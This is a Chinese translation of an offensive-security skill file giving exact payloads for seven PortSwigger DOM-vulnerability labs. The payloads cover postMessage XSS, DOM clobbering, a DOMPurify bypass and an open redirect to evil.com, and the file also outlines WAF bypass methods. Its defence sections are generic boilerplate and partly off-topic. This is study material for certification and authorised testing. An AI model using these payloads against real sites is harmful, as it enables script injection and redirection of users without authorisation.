---
name: DOM-based Vulnerabilities — Complete Deep Dive
title: 基于 DOM 的漏洞 — 完整深度解析
description: 完整的 PortSwigger 深度解析，包含每个实验变体的精确 Payload，以及零日技术
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [portswigger, deep-dive, exploitation, zero-day, lab-solutions]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/dom-vulns/SKILL.md
license: Apache-2.0（仓库 LICENSE）
author: 未署名（上游仓库）
---

# 基于 DOM 的漏洞 — 完整深度解析

> **深度解析实验手册** — 每个 PortSwigger 实验变体，附带精确 Payload、
> 绕过技术与零日扩展。难度：🟢 学徒 🟡 从业者 🔴 专家

## 使用场景
- 备考 BSCP（Burp Suite Certified Practitioner）认证
- 针对真实目标测试这些漏洞类别
- 漏洞赏金狩猎 — 这些确切的技术能发现真实漏洞
- 构建漏洞利用链

## 前置条件
- Burp Suite Professional（Community 版对大多数场景适用）
- 已配置代理的浏览器
- 用于 OOB 测试的 Burp Collaborator 或 interactsh


## 工作流程
### 阶段 1：侦察
- 识别输入向量、参数与应用程序行为。
### 阶段 2：利用
- 应用标准的实验 Payload。
### 阶段 3：零日升级
- 对过滤器进行模糊测试、绕过 WAF，并与其他漏洞组合。

## 实验手册

### 实验 1：DOM XSS 网页消息 🟡 从业者
```html
<iframe src="https://TARGET" onload="this.contentWindow.postMessage('<img src=1 onerror=print()>','*')">
```
目标监听 `message` 事件并写入 `innerHTML`，且未做来源检查。
---

### 实验 2：网页消息 + JS URL 🟡 从业者
```html
<iframe src="https://TARGET" onload="this.contentWindow.postMessage('javascript:print()//http:','*')">
```
消息处理器检查 `indexOf('http:')` — 将其附加在 `//` 注释之后。
---

### 实验 3：网页消息 + JSON.parse 🟡 从业者
```html
<iframe src="https://TARGET" onload='this.contentWindow.postMessage("{\"type\":\"load-channel\",\"url\":\"javascript:print()\"}","*")'>
```
---

### 实验 4：DOM 开放重定向 🟡 从业者
```
https://TARGET/post?postId=1&url=https://evil.com
```
---

### 实验 5：DOM cookie 操纵 🟡 从业者
```html
<iframe src="https://TARGET/product?productId=1&'><script>print()</script>" onload="if(!window.x)this.src='https://TARGET';window.x=1;">
```
---

### 实验 6：DOM clobbering XSS 🟡 从业者
```html
<a id=defaultAvatar><a id=defaultAvatar name=avatar href="1:alert(1)//">
```
覆盖（clobber）`src` 属性中使用的 `defaultAvatar.avatar` 属性。
---

### 实验 7：利用 clobbering 绕过 HTML 过滤器 🔴 专家
```html
<form id=x tabindex=0 onfocus=print()><input id=attributes>
```
覆盖 `element.attributes`，使 DOMPurify 无法枚举并移除事件处理器。
---


## 蓝队检测
- 监控访问日志中的异常 Payload。
- 在适用处实施严格的输入验证与参数化查询。
- 创建掩盖通用攻击模式的 WAF 规则。

## 零日研究方法论
当标准技术不起作用时：
1. **识别过滤器**：哪些字符/模式被阻止？
2. **研究绕过方法**：在 GitHub、Twitter、PortSwigger Research 上搜索新技术
3. **大量模糊测试**：使用 Burp Intruder 配合自定义字符集/标签列表
4. **串联漏洞**：将两个中危发现组合成一个严重发现
5. **检查编码层**：URL、HTML 实体、Unicode、双重编码、XML 实体


## 关键概念
| 概念 | 描述 |
|---------|-------------|
| PortSwigger 向量 | 针对漏洞类别的标准化方法。 |
| Payload 编码 | 修改 Payload 以绕过基础字符串匹配的 WAF。 |


## 输出格式
```
漏洞深度解析报告
==============================
目标向量：[端点]
绕过技术：[绕过说明]
使用的 Payload：[Payload]
影响说明：[影响]
```

## 🔵 蓝队
- 部署健壮的 WAF 规则以检测异常。
- 监控日志中的异常访问模式。

## 🛡️ 修复与缓解策略
- **输入验证：** 对所有输入进行清洗与严格的类型检查。
- **最小权限：** 约束组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- [PortSwigger Web Security Academy](https://portswigger.net/web-security)
- [PortSwigger All Labs](https://portswigger.net/web-security/all-labs)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/dom-vulns/SKILL.md)
> 作者：未署名（上游仓库）；许可证：Apache-2.0（仓库 LICENSE）
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
